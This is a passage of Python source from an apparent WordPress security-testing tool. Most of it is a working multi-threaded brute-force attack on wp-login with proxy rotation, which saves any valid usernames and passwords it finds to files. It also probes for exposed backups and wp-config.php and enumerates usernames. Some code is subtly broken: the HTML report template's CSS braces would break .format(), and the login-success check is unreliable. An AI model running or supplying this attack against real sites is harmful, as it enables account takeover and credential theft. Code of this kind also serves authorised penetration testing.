            'Dashboard' in response.text,
            'wp-admin-bar' in response.text,
            'admin-menu' in response.text,
            f'Howdy, {username}' in response.text,
            'Welcome to WordPress' in response.text,
            
            # Admin area indicators
            '/wp-admin/profile.php' in response.text,
            'Screen Options' in response.text,
            'Help' in response.text
        ]
        
        # Check for error indicators
        error_indicators = [
            'ERROR:',
            'Invalid username',
            'The password you entered',
            'Lost your password',
            'login_error',
            'incorrect_password'
        ]
        
        # If any error indicator is present, login failed
        for error in error_indicators:
            if error in response.text:
                return False
        
        # If any success indicator is present, login succeeded
        for indicator in success_indicators:
            if indicator:
                return True
        
        return False
    
    def brute_force_attack(self, mode="both", specific_username=None, 
                          specific_password=None, max_workers=5, 
                          max_attempts=None, stop_on_success=True):
        """
        Perform brute force attack on WordPress login
        
        Args:
            mode (str): "both", "username_only", "password_only", "single"
            specific_username (str): Specific username for password_only mode
            specific_password (str): Specific password for username_only mode
            max_workers (int): Number of concurrent threads
            max_attempts (int): Maximum number of attempts
            stop_on_success (bool): Stop after first successful login
        """
        self.print_test_header("Brute Force Attack", 
                             f"Testing login credentials (Mode: {mode})")
        
        # Verify login page is accessible
        if not self.test_login_page():
            self.print_result("FAILED", "Cannot proceed with brute force - login page not accessible")
            return []
        
        login_url = self.base_url + self.wp_paths['login']
        self.print_result("INFO", f"Target login URL: {login_url}")
        
        # Generate test combinations based on mode
        test_combinations = []
        
        if mode == "both":
            for username in self.username_list:
                for password in self.password_list:
                    test_combinations.append((username, password))
        elif mode == "username_only" and specific_password:
            for username in self.username_list:
                test_combinations.append((username, specific_password))
        elif mode == "password_only" and specific_username:
            for password in self.password_list:
                test_combinations.append((specific_username, password))
        elif mode == "single" and specific_username and specific_password:
            test_combinations.append((specific_username, specific_password))
        else:
            self.print_result("FAILED", f"Invalid mode or missing parameters: {mode}")
            return []
        
        # Limit attempts if specified
        if max_attempts and len(test_combinations) > max_attempts:
            test_combinations = random.sample(test_combinations, max_attempts)
            self.print_result("INFO", f"Limited to {max_attempts} random attempts")
        
        total_tests = len(test_combinations)
        self.print_result("INFO", 
                         f"Total combinations to test: {total_tests:,}",
                         "", 
                         f"Mode: {mode}, Workers: {max_workers}")
        
        if total_tests == 0:
            self.print_result("WARNING", "No test combinations generated")
            return []
        
        # Progress tracking
        found_credentials = []
        tested = 0
        start_time = time.time()
        
        # Display progress bar
        print(f"\n{Fore.CYAN}[*] Starting brute force attack...{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}Progress:{Style.RESET_ALL}")
        
        # Thread worker function
        def test_worker(username, password):
            try:
                # Rotate proxy if available
                if self.proxy_list:
                    self.session.proxies.update(self.rotate_proxy())
                
                success, response, cookies = self.test_single_login(username, password)
                
                if success:
                    return True, username, password, cookies
                else:
                    return False, username, password, None
                    
            except Exception as e:
                return None, username, password, str(e)
        
        # Execute with thread pool
        with ThreadPoolExecutor(max_workers=max_workers) as executor:
            # Submit all tasks
            future_to_cred = {
                executor.submit(test_worker, user, pwd): (user, pwd) 
                for user, pwd in test_combinations
            }
            
            # Process results as they complete
            for future in as_completed(future_to_cred):
                tested += 1
                username, password = future_to_cred[future]
                
                try:
                    result = future.result(timeout=30)
                    
                    if result[0] is None:  # Error
                        error_msg = result[3]
                        self.print_result("WARNING", 
                                         f"Error testing {username}:{password}",
                                         "", f"Error: {error_msg[:50]}")
                    elif result[0]:  # Success
                        username, password, cookies = result[1], result[2], result[3]
                        credential = f"{username}:{password}"
                        
                        self.print_result("CRITICAL",
                                         f"✅ SUCCESSFUL LOGIN: {credential}",
                                         login_url,
                                         "CRITICAL: Valid credentials found!")
                        
                        found_credentials.append({
                            'username': username,
                            'password': password,
                            'cookies': cookies,
                            'timestamp': datetime.now().isoformat(),
                            'url': login_url
                        })
                        
                        self.results["brute_force_results"]["successful_logins"].append(credential)
                        self.add_critical_issue(f"Valid credentials found: {credential}", login_url)
                        
                        if stop_on_success:
                            # Cancel remaining tasks
                            executor.shutdown(wait=False)
                            for f in future_to_cred:
                                f.cancel()
                            break
                    else:  # Failed login
                        self.results["brute_force_results"]["failed_logins"] += 1
                
                except Exception as e:
                    self.print_result("WARNING", 
                                     f"Exception testing {username}:{password}",
                                     "", f"Exception: {str(e)[:50]}")
                
                # Update progress every 10 attempts
                if tested % 10 == 0 or tested == total_tests:
                    self.update_progress(tested, total_tests, len(found_credentials), start_time)
        
        # Final progress update
        self.update_progress(tested, total_tests, len(found_credentials), start_time, final=True)
        
        # Summary
        elapsed_time = time.time() - start_time
        self.results["brute_force_results"]["attempts"] = tested
        
        if found_credentials:
            self.print_result("CRITICAL",
                             f"Found {len(found_credentials)} valid credentials in {elapsed_time:.1f}s!",
                             "",
                             f"Tested {tested}/{total_tests} combinations ({tested/elapsed_time:.1f} req/sec)")
            
            # Display found credentials
            print(f"\n{Fore.RED}{'='*60}")
            print(f"🔥 CRITICAL FINDINGS - VALID CREDENTIALS")
            print(f"{'='*60}{Style.RESET_ALL}")
            
            for i, cred in enumerate(found_credentials, 1):
                print(f"{Fore.RED}{i}. {Fore.YELLOW}Username: {Fore.WHITE}{cred['username']}")
                print(f"   {Fore.YELLOW}Password: {Fore.WHITE}{cred['password']}")
                print(f"   {Fore.CYAN}URL: {Fore.WHITE}{cred['url']}")
                print(f"   {Fore.CYAN}Time: {Fore.WHITE}{cred['timestamp']}")
                print()
            
            # Save credentials to file
            self.save_credentials(found_credentials)
            
        else:
            self.print_result("SUCCESS",
                             f"No valid credentials found in {elapsed_time:.1f}s",
                             "",
                             f"Tested {tested}/{total_tests} combinations")
        
        return found_credentials
    
    def update_progress(self, current, total, found, start_time, final=False):
        """Update progress display"""
        progress = (current / total) * 100
        elapsed = time.time() - start_time
        speed = current / elapsed if elapsed > 0 else 0
        
        # Progress bar
        bar_length = 40
        filled_length = int(bar_length * current // total)
        bar = '█' * filled_length + '░' * (bar_length - filled_length)
        
        if final:
            end_char = "\n"
        else:
            end_char = "\r"
        
        print(f"  {Fore.CYAN}[{bar}] {progress:5.1f}% | "
              f"{Fore.YELLOW}{current:,}/{total:,} | "
              f"{Fore.GREEN}{speed:.1f} req/sec | "
              f"{Fore.RED if found else Fore.GREEN}Found: {found}{Style.RESET_ALL}", 
              end=end_char, flush=True)
    
    def save_credentials(self, credentials):
        """Save found credentials to file"""
        if not credentials:
            return
        
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        creds_file = os.path.join(self.reports_dir, f"found_credentials_{timestamp}.json")
        
        try:
            with open(creds_file, 'w', encoding='utf-8') as f:
                json.dump(credentials, f, indent=4, ensure_ascii=False)
            
            self.print_result("SUCCESS",
                             f"Credentials saved to: {creds_file}",
                             "",
                             f"Total credentials: {len(credentials)}")
            
            # Also save in simple text format
            txt_file = os.path.join(self.reports_dir, f"found_credentials_{timestamp}.txt")
            with open(txt_file, 'w', encoding='utf-8') as f:
                f.write(f"WordPress Credentials Found\n")
                f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Target: {self.base_url}\n")
                f.write(f"=" * 60 + "\n\n")
                
                for i, cred in enumerate(credentials, 1):
                    f.write(f"[{i}] Username: {cred['username']}\n")
                    f.write(f"    Password: {cred['password']}\n")
                    f.write(f"    Found at: {cred['timestamp']}\n")
                    f.write(f"    Login URL: {cred['url']}\n")
                    f.write(f"-" * 40 + "\n")
            
            self.print_result("INFO", f"Text report saved to: {txt_file}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error saving credentials: {str(e)}")
    
    def add_critical_issue(self, issue, url=""):
        """Add critical issue to results"""
        self.results["critical_issues"].append({
            "issue": issue,
            "url": url,
            "timestamp": datetime.now().isoformat()
        })
    
    def test_security_headers(self):
        """Test HTTP security headers"""
        self.print_test_header("Security Headers", "Checking HTTP security headers")
        
        response = self.safe_request(self.base_url)
        
        if not response:
            self.print_result("FAILED", "Could not retrieve headers")
            return
        
        headers = response.headers
        missing_headers = []
        
        security_headers = {
            'X-Frame-Options': {
                'description': 'Prevents clickjacking attacks',
                'recommended': ['DENY', 'SAMEORIGIN']
            },
            'X-Content-Type-Options': {
                'description': 'Prevents MIME type sniffing',
                'recommended': ['nosniff']
            },
            'X-XSS-Protection': {
                'description': 'Cross-site scripting protection',
                'recommended': ['1; mode=block']
            },
            'Content-Security-Policy': {
                'description': 'Content Security Policy',
                'recommended': ['Any CSP present']
            },
            'Strict-Transport-Security': {
                'description': 'HTTP Strict Transport Security',
                'recommended': ['max-age=']
            },
            'Referrer-Policy': {
                'description': 'Referrer policy',
                'recommended': ['no-referrer', 'strict-origin-when-cross-origin', 'same-origin']
            },
            'Permissions-Policy': {
                'description': 'Permissions policy',
                'recommended': ['Any permissions policy present']
            }
        }
        
        for header, info in security_headers.items():
            if header in headers:
                header_value = headers[header]
                is_recommended = any(rec in header_value for rec in info['recommended'])
                
                if is_recommended:
                    self.print_result("SUCCESS", 
                                     f"{header}: {header_value[:50]}...",
                                     "", 
                                     info['description'])
                else:
                    self.print_result("WARNING",
                                     f"{header} present but not optimal",
                                     "",
                                     f"Value: {header_value[:50]}... | {info['description']}")
            else:
                self.print_result("FAILED",
                                 f"{header} header missing",
                                 "",
                                 info['description'])
                missing_headers.append(header)
        
        # Calculate security headers score
        if security_headers:
            score = ((len(security_headers) - len(missing_headers)) / len(security_headers)) * 100
            self.print_result("INFO",
                             f"Security Headers Score: {score:.1f}%",
                             "",
                             f"Missing: {len(missing_headers)}/{len(security_headers)} headers")
    
    def test_ssl_tls(self):
        """Test SSL/TLS configuration"""
        self.print_test_header("SSL/TLS Security", "Checking SSL certificate and configuration")
        
        if not self.base_url.startswith('https://'):
            self.print_result("WARNING", "Site not using HTTPS", self.base_url)
            return
        
        try:
            hostname = urllib.parse.urlparse(self.base_url).hostname
            port = 443
            
            # Create SSL context
            context = ssl.create_default_context()
            
            with socket.create_connection((hostname, port), timeout=10) as sock:
                with context.wrap_socket(sock, server_hostname=hostname) as ssock:
                    cert = ssock.getpeercert()
                    
                    # Check certificate validity
                    cert_expires = ssl.cert_time_to_seconds(cert['notAfter'])
                    current_time = time.time()
                    days_remaining = (cert_expires - current_time) / 86400
                    
                    if days_remaining > 30:
                        self.print_result("SUCCESS",
                                         f"SSL certificate valid for {days_remaining:.0f} more days",
                                         "",
                                         f"Expires: {cert['notAfter']}")
                    elif days_remaining > 0:
                        self.print_result("WARNING",
                                         f"SSL certificate expires in {days_remaining:.0f} days",
                                         "",
                                         f"Expires: {cert['notAfter']}")
                    else:
                        self.print_result("CRITICAL",
                                         "SSL certificate has expired!",
                                         "",
                                         f"Expired: {cert['notAfter']}")
                    
                    # Check TLS version
                    tls_version = ssock.version()
                    if tls_version in ['TLSv1.2', 'TLSv1.3']:
                        self.print_result("SUCCESS",
                                         f"TLS version: {tls_version}",
                                         "",
                                         "Using secure TLS version")
                    else:
                        self.print_result("WARNING",
                                         f"TLS version: {tls_version}",
                                         "",
                                         "Consider upgrading to TLS 1.2 or higher")
                    
                    # Check cipher
                    cipher = ssock.cipher()
                    if cipher:
                        self.print_result("INFO",
                                         f"Cipher: {cipher[0]}",
                                         "",
                                         f"Bits: {cipher[2]}")
        
        except Exception as e:
            self.print_result("WARNING", f"SSL/TLS check failed: {str(e)[:50]}")
    
    def test_backup_files(self):
        """Test for backup files exposure"""
        self.print_test_header("Backup Files", "Checking for exposed backup files")
        
        backup_patterns = [
            'backup', 'back', 'bak', 'old', 'temp', 'tmp', 
            'archive', 'copy', 'duplicate', 'save'
        ]
        
        extensions = [
            '.zip', '.tar', '.tar.gz', '.tgz', '.rar', '.7z',
            '.sql', '.db', '.dump', '.backup', '.bak',
            '.txt', '.log', '.old', '.tmp', '.temp'
        ]
        
        found_backups = []
        
        for pattern in backup_patterns[:3]:  # Limit to first 3 patterns
            for ext in extensions[:5]:  # Limit to first 5 extensions
                test_urls = [
                    f"{self.base_url}/{pattern}{ext}",
                    f"{self.base_url}/{pattern}.wp{ext}",
                    f"{self.base_url}/wp-{pattern}{ext}",
                    f"{self.base_url}/database{ext}",
                    f"{self.base_url}/wp_backup{ext}"
                ]
                
                for test_url in test_urls:
                    response = self.safe_request(test_url)
                    if response and response.status_code == 200:
                        # Check if it looks like a backup file
                        if len(response.content) > 100:  # Not empty
                            found_backups.append(test_url)
                            self.print_result("FAILED",
                                             f"Backup file found: {test_url}",
                                             test_url,
                                             f"Size: {len(response.content):,} bytes")
                            break  # Move to next pattern
        
        if not found_backups:
            self.print_result("SUCCESS", "No exposed backup files found")
    
    def test_wp_config(self):
        """Test for wp-config.php exposure"""
        self.print_test_header("WP-Config Security", "Checking wp-config.php exposure")
        
        config_urls = [
            self.base_url + '/wp-config.php',
            self.base_url + '/wp-config.php.bak',
            self.base_url + '/wp-config.php.save',
            self.base_url + '/wp-config.php.old',
            self.base_url + '/wp-config.php.backup',
            self.base_url + '/wp-config.php~',
            self.base_url + '/wp-config.txt',
            self.base_url + '/configuration.php'
        ]
        
        for config_url in config_urls:
            response = self.safe_request(config_url)
            if response and response.status_code == 200:
                # Check if it contains WordPress configuration
                if 'DB_NAME' in response.text or 'database' in response.text.lower():
                    self.print_result("CRITICAL",
                                     "wp-config.php file exposed!",
                                     config_url,
                                     "CRITICAL: Database credentials may be exposed")
                    self.add_critical_issue("wp-config.php file exposed", config_url)
                    return
        
        self.print_result("SUCCESS", "wp-config.php not publicly accessible")
    
    def test_user_enumeration(self):
        """Test for user enumeration vulnerabilities"""
        self.print_test_header("User Enumeration", "Testing for user discovery methods")
        
        # Method 1: Author archives
        for i in range(1, 11):  # Check first 10 user IDs
            author_url = f"{self.base_url}/?author={i}"
            response = self.safe_request(author_url, allow_redirects=False)
            
            if response and response.status_code == 301:
                location = response.headers.get('Location', '')
                if 'author' in location or 'user' in location:
                    username = location.split('/')[-2] if location.endswith('/') else location.split('/')[-1]
                    self.print_result("FAILED",
                                     f"User enumeration via author parameter",
                                     author_url,
                                     f"Username discovered: {username}")
                    self.results["wordpress_info"]["users"].append(username)
                    break
        
        # Method 2: REST API (already tested in test_rest_api_security)
        
        # Method 3: Login page errors
        login_url = self.base_url + self.wp_paths['login']
        
        # Test with invalid username
        test_data = {
            'log': 'nonexistentuser12345',
            'pwd': 'wrongpassword',
            'wp-submit': 'Log In'
        }
        
        response = self.safe_request(login_url, method="POST", data=test_data)
        if response and 'Invalid username' in response.text:
            self.print_result("FAILED",
                             "Username enumeration via login errors",
                             login_url,
                             "Attackers can determine valid usernames")
        
        # Method 4: oEmbed user discovery
        oembed_url = f"{self.base_url}/wp-json/oembed/1.0/embed"
        response = self.safe_request(oembed_url)
        if response and response.status_code == 200:
            self.print_result("INFO",
                             "oEmbed endpoint accessible",
                             oembed_url,
                             "May expose user information")
    
    def generate_report(self):
        """Generate comprehensive security report"""
        self.print_test_header("Generating Report", "Creating security assessment report")
        
        # Calculate security score
        self.calculate_security_score()
        
        # Generate recommendations
        self.generate_recommendations()
        
        # Save report
        self.save_complete_report()
        
        # Display summary
        self.display_summary()
    
    def calculate_security_score(self):
        """Calculate overall security score"""
        total_possible = 100
        deductions = 0
        
        # Deduct for critical issues
        deductions += len(self.results["critical_issues"]) * 15
        
        # Deduct for failed tests
        deductions += self.stats["failed"] * 5
        
        # Deduct for warnings
        deductions += self.stats["warnings"] * 2
        
        # Cap deductions
        deductions = min(deductions, 90)
        
        score = max(10, total_possible - deductions)  # Minimum 10%
        self.results["security_score"] = round(score, 1)
    
    def generate_recommendations(self):
        """Generate security recommendations based on findings"""
        recommendations = []
        
        # Critical issues
        if self.results["critical_issues"]:
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": "Immediately address critical issues listed above",
                "action": "Review and fix all critical vulnerabilities"
            })
        
        # Brute force findings
        if self.results["brute_force_results"]["successful_logins"]:
            recommendations.append({
                "priority": "CRITICAL",
                "recommendation": "Change all passwords immediately",
                "action": "Use strong, unique passwords and enable 2FA"
            })
        
        if not self.results["brute_force_results"]["rate_limiting"]:
            recommendations.append({
                "priority": "HIGH",
                "recommendation": "Implement login attempt limiting",
                "action": "Install security plugin or implement rate limiting"
            })
        
        # Security headers
        recommendations.append({
            "priority": "MEDIUM",
            "recommendation": "Implement missing security headers",
            "action": "Configure .htaccess or web server for security headers"
        })
        
        # WordPress updates
        recommendations.append({
            "priority": "HIGH",
            "recommendation": "Keep WordPress core, themes, and plugins updated",
            "action": "Enable automatic updates or update manually"
        })
        
        # Backups
        recommendations.append({
            "priority": "MEDIUM",
            "recommendation": "Implement regular backups",
            "action": "Use backup plugin and store backups offsite"
        })
        
        # Security plugins
        recommendations.append({
            "priority": "MEDIUM",
            "recommendation": "Install WordPress security plugin",
            "action": "Consider Wordfence, Sucuri, or iThemes Security"
        })
        
        self.results["recommendations"] = recommendations
    
    def save_complete_report(self):
        """Save complete report to file"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        
        # JSON report
        json_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.json")
        try:
            with open(json_file, 'w', encoding='utf-8') as f:
                json.dump(self.results, f, indent=4, ensure_ascii=False, default=str)
            self.print_result("SUCCESS", f"JSON report saved: {json_file}")
        except Exception as e:
            self.print_result("FAILED", f"Error saving JSON report: {str(e)}")
        
        # HTML report
        html_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.html")
        self.generate_html_report(html_file)
        
        # Text report
        txt_file = os.path.join(self.reports_dir, f"security_report_{timestamp}.txt")
        self.generate_text_report(txt_file)
    
    def generate_html_report(self, filename):
        """Generate HTML report"""
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                f.write("""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WordPress Security Report</title>
    <style>
        body { font-family: Arial, sans-serif; margin: 0; padding: 20px; background: #f5f5f5; }
        .container { max-width: 1200px; margin: 0 auto; background: white; padding: 30px; border-radius: 10px; box-shadow: 0 0 20px rgba(0,0,0,0.1); }
        h1 { color: #333; border-bottom: 3px solid #4CAF50; padding-bottom: 10px; }
        h2 { color: #555; margin-top: 30px; border-left: 5px solid #4CAF50; padding-left: 15px; }
        h3 { color: #666; }
        .critical { color: #dc3545; font-weight: bold; }
        .warning { color: #ffc107; font-weight: bold; }
        .success { color: #28a745; font-weight: bold; }
        .info { color: #17a2b8; }
        .stat-box { background: #f8f9fa; border: 1px solid #dee2e6; border-radius: 5px; padding: 15px; margin: 10px 0; }
        .score { font-size: 48px; font-weight: bold; text-align: center; margin: 20px 0; }
        .score-good { color: #28a745; }
        .score-medium { color: #ffc107; }
        .score-poor { color: #dc3545; }
        table { width: 100%; border-collapse: collapse; margin: 20px 0; }
        th, td { padding: 12px; text-align: left; border-bottom: 1px solid #ddd; }
        th { background-color: #4CAF50; color: white; }
        tr:hover { background-color: #f5f5f5; }
        .timestamp { color: #6c757d; font-size: 0.9em; }
    </style>
</head>
<body>
    <div class="container">
        <h1>🔒 WordPress Security Assessment Report</h1>
        <div class="timestamp">Generated: {timestamp}</div>
        
        <h2>📊 Executive Summary</h2>
        <div class="stat-box">
            <div class="score {score_class}">{security_score}%</div>
            <p><strong>Target:</strong> {target_url}</p>
            <p><strong>Scan Duration:</strong> {duration:.1f} seconds</p>
            <p><strong>Tests Performed:</strong> {total_tests}</p>
            <p><strong>Critical Issues:</strong> {critical_count}</p>
        </div>
        
        <h2>🚨 Critical Issues ({critical_count})</h2>
        {critical_section}
        
        <h2>📈 Test Results</h2>
        <table>
            <tr><th>Test Type</th><th>Passed</th><th>Failed</th><th>Warnings</th></tr>
            {test_results}
        </table>
        
        <h2>🔑 Authentication Findings</h2>
        {auth_section}
        
        <h2>💡 Recommendations</h2>
        {recommendations_section}
        
        <h2>📝 Detailed Findings</h2>
        {detailed_findings}
        
        <footer style="margin-top: 50px; text-align: center; color: #6c757d; border-top: 1px solid #dee2e6; padding-top: 20px;">
            <p>Generated by WordPress Security Tester v3.0</p>
            <p>Scan completed: {current_time}</p>
        </footer>
    </div>
</body>
</html>""".format(
                    timestamp=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    target_url=self.base_url,
                    security_score=self.results["security_score"],
                    score_class="score-good" if self.results["security_score"] >= 70 else "score-medium" if self.results["security_score"] >= 40 else "score-poor",
                    duration=self.results["scan_info"]["duration"],
                    total_tests=self.stats["total_tests"],
                    critical_count=len(self.results["critical_issues"]),
                    current_time=datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
                    critical_section=self._generate_html_critical_section(),
                    test_results=self._generate_html_test_results(),
                    auth_section=self._generate_html_auth_section(),
                    recommendations_section=self._generate_html_recommendations(),
                    detailed_findings=self._generate_html_detailed_findings()
                ))
            
            self.print_result("SUCCESS", f"HTML report saved: {filename}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating HTML report: {str(e)}")
    
    def _generate_html_critical_section(self):
        """Generate HTML for critical issues section"""
        if not self.results["critical_issues"]:
            return '<p class="success">✅ No critical issues found!</p>'
        
        html = '<table>'
        html += '<tr><th>Issue</th><th>URL</th><th>Time</th></tr>'
        
        for issue in self.results["critical_issues"][:10]:  # Limit to 10
            html += f'''
            <tr>
                <td class="critical">🔥 {issue['issue']}</td>
                <td><a href="{issue['url']}" target="_blank">{issue['url'][:50]}...</a></td>
                <td class="timestamp">{issue['timestamp']}</td>
            </tr>
            '''
        
        html += '</table>'
        return html
    
    def _generate_html_test_results(self):
        """Generate HTML for test results table"""
        return f'''
        <tr><td>Security Tests</td>
            <td class="success">{self.stats["passed"]}</td>
            <td class="critical">{self.stats["failed"]}</td>
            <td class="warning">{self.stats["warnings"]}</td>
        </tr>
        <tr><td>Brute Force</td>
            <td class="success">{len(self.results["brute_force_results"]["successful_logins"])} found</td>
            <td class="critical">{self.results["brute_force_results"]["failed_logins"]} failed</td>
            <td class="warning">{self.results["brute_force_results"]["attempts"]} attempts</td>
        </tr>
        '''
    
    def _generate_html_auth_section(self):
        """Generate HTML for authentication findings"""
        if not self.results["brute_force_results"]["successful_logins"]:
            return '<p class="success">✅ No valid credentials found during brute force testing.</p>'
        
        html = '<table>'
        html += '<tr><th>Username</th><th>Password</th><th>Found At</th></tr>'
        
        for cred in self.results["brute_force_results"]["successful_logins"][:5]:  # Limit to 5
            parts = cred.split(':')
            if len(parts) >= 2:
                username, password = parts[0], parts[1]
                html += f'''
                <tr>
                    <td class="critical">{username}</td>
                    <td class="critical">{password}</td>
                    <td class="timestamp">{datetime.now().strftime("%H:%M:%S")}</td>
                </tr>
                '''
        
        html += '</table>'
        
        if len(self.results["brute_force_results"]["successful_logins"]) > 5:
            html += f'<p class="info">... and {len(self.results["brute_force_results"]["successful_logins"]) - 5} more credentials found.</p>'
        
        return html
    
    def _generate_html_recommendations(self):
        """Generate HTML for recommendations section"""
        if not self.results["recommendations"]:
            return '<p class="info">No specific recommendations available.</p>'
        
        html = '<table>'
        html += '<tr><th>Priority</th><th>Recommendation</th><th>Action</th></tr>'
        
        for rec in self.results["recommendations"][:10]:  # Limit to 10
            priority_class = "critical" if rec["priority"] == "CRITICAL" else "warning" if rec["priority"] == "HIGH" else "info"
            html += f'''
            <tr>
                <td class="{priority_class}">{rec["priority"]}</td>
                <td>{rec["recommendation"]}</td>
                <td>{rec["action"]}</td>
            </tr>
            '''
        
        html += '</table>'
        return html
    
    def _generate_html_detailed_findings(self):
        """Generate HTML for detailed findings"""
        html = '<h3>Security Tests</h3>'
        
        categories = [
            ("authentication_tests", "Authentication Tests"),
            ("authorization_tests", "Authorization Tests"),
            ("injection_tests", "Injection Tests"),
            ("information_disclosure", "Information Disclosure"),
            ("misconfiguration_tests", "Misconfiguration Tests")
        ]
        
        for key, title in categories:
            items = self.results["security_tests"].get(key, [])
            if items:
                html += f'<h4>{title}</h4><ul>'
                for item in items[:5]:  # Limit to 5 per category
                    html += f'<li>{item}</li>'
                if len(items) > 5:
                    html += f'<li class="info">... and {len(items) - 5} more findings</li>'
                html += '</ul>'
        
        return html
    
    def generate_text_report(self, filename):
        """Generate text report"""
        try:
            with open(filename, 'w', encoding='utf-8') as f:
                f.write("=" * 80 + "\n")
                f.write("WORDPRESS SECURITY ASSESSMENT REPORT\n")
                f.write("=" * 80 + "\n\n")
                
                f.write(f"Target URL: {self.base_url}\n")
                f.write(f"Scan Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Security Score: {self.results['security_score']}%\n")
                f.write(f"Scan Duration: {self.results['scan_info']['duration']:.1f} seconds\n")
                f.write("\n" + "=" * 80 + "\n\n")
                
                # Statistics
                f.write("SCAN STATISTICS\n")
                f.write("-" * 40 + "\n")
                f.write(f"Total Tests: {self.stats['total_tests']}\n")
                f.write(f"Tests Passed: {self.stats['passed']}\n")
                f.write(f"Tests Failed: {self.stats['failed']}\n")
                f.write(f"Tests Warning: {self.stats['warnings']}\n")
                f.write(f"Critical Issues: {self.stats['critical']}\n")
                f.write("\n")
                
                # Critical Issues
                f.write("CRITICAL ISSUES\n")
                f.write("-" * 40 + "\n")
                if self.results["critical_issues"]:
                    for i, issue in enumerate(self.results["critical_issues"], 1):
                        f.write(f"{i}. {issue['issue']}\n")
                        f.write(f"   URL: {issue['url']}\n")
                        f.write(f"   Time: {issue['timestamp']}\n")
                        f.write("\n")
                else:
                    f.write("No critical issues found.\n")
                f.write("\n")
                
                # Authentication Results
                f.write("AUTHENTICATION FINDINGS\n")
                f.write("-" * 40 + "\n")
                if self.results["brute_force_results"]["successful_logins"]:
                    f.write("VALID CREDENTIALS FOUND:\n")
                    for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"], 1):
                        f.write(f"{i}. {cred}\n")
                    f.write(f"\nTotal Attempts: {self.results['brute_force_results']['attempts']}\n")
                    f.write(f"Failed Logins: {self.results['brute_force_results']['failed_logins']}\n")
                else:
                    f.write("No valid credentials found.\n")
                f.write("\n")
                
                # Recommendations
                f.write("RECOMMENDATIONS\n")
                f.write("-" * 40 + "\n")
                if self.results["recommendations"]:
                    for i, rec in enumerate(self.results["recommendations"], 1):
                        f.write(f"{i}. [{rec['priority']}] {rec['recommendation']}\n")
                        f.write(f"   Action: {rec['action']}\n\n")
                else:
                    f.write("No specific recommendations.\n")
                f.write("\n")
                
                # Detailed Findings
                f.write("DETAILED FINDINGS\n")
                f.write("-" * 40 + "\n")
                for category, items in self.results["security_tests"].items():
                    if items:
                        f.write(f"\n{category.upper().replace('_', ' ')}:\n")
                        for item in items:
                            f.write(f"  • {item}\n")
                
                f.write("\n" + "=" * 80 + "\n")
                f.write("END OF REPORT\n")
                f.write("=" * 80 + "\n")
            
            self.print_result("SUCCESS", f"Text report saved: {filename}")
            
        except Exception as e:
            self.print_result("FAILED", f"Error generating text report: {str(e)}")
    
    def display_summary(self):
        """Display scan summary in terminal"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📊 SECURITY SCAN SUMMARY")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        # Security Score with color
        score = self.results["security_score"]
        if score >= 80:
            score_color = Fore.GREEN
            rating = "EXCELLENT"
        elif score >= 60:
            score_color = Fore.YELLOW
            rating = "GOOD"
        elif score >= 40:
            score_color = Fore.YELLOW
            rating = "FAIR"
        else:
            score_color = Fore.RED
            rating = "POOR"
        
        print(f"\n{Fore.WHITE}Security Score: {score_color}{score}% {rating}{Style.RESET_ALL}")
        print(f"{Fore.WHITE}Target: {Fore.CYAN}{self.base_url}{Style.RESET_ALL}")
        print(f"{Fore.WHITE}Duration: {Fore.CYAN}{self.results['scan_info']['duration']:.1f}s{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}📈 Statistics:{Style.RESET_ALL}")
        print(f"  {Fore.GREEN}✓ Passed: {self.stats['passed']}{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}⚠ Warnings: {self.stats['warnings']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}✗ Failed: {self.stats['failed']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}🔥 Critical: {self.stats['critical']}{Style.RESET_ALL}")
        print(f"  {Fore.WHITE}Total Tests: {self.stats['total_tests']}{Style.RESET_ALL}")
        
        # Critical Issues
        if self.results["critical_issues"]:
            print(f"\n{Fore.RED}🚨 CRITICAL ISSUES ({len(self.results['critical_issues'])}):{Style.RESET_ALL}")
            for i, issue in enumerate(self.results["critical_issues"][:3], 1):  # Show top 3
                print(f"  {Fore.RED}{i}. {issue['issue']}{Style.RESET_ALL}")
                print(f"     {Fore.CYAN}URL: {issue['url'][:60]}...{Style.RESET_ALL}")
            if len(self.results["critical_issues"]) > 3:
                print(f"  {Fore.YELLOW}... and {len(self.results['critical_issues']) - 3} more{Style.RESET_ALL}")
        
        # Found Credentials
        if self.results["brute_force_results"]["successful_logins"]:
            print(f"\n{Fore.RED}🔑 VALID CREDENTIALS FOUND:{Style.RESET_ALL}")
            for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"][:3], 1):
                print(f"  {Fore.RED}{i}. {cred}{Style.RESET_ALL}")
            if len(self.results["brute_force_results"]["successful_logins"]) > 3:
                print(f"  {Fore.YELLOW}... and {len(self.results['brute_force_results']['successful_logins']) - 3} more{Style.RESET_ALL}")
        
        # Report files
        print(f"\n{Fore.GREEN}📁 Reports Generated:{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}• JSON Report: {self.reports_dir}/security_report_*.json{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}• HTML Report: {self.reports_dir}/security_report_*.html{Style.RESET_ALL}")
        print(f"  {Fore.CYAN}• Text Report: {self.reports_dir}/security_report_*.txt{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}💡 Next Steps:{Style.RESET_ALL}")
        if self.results["critical_issues"]:
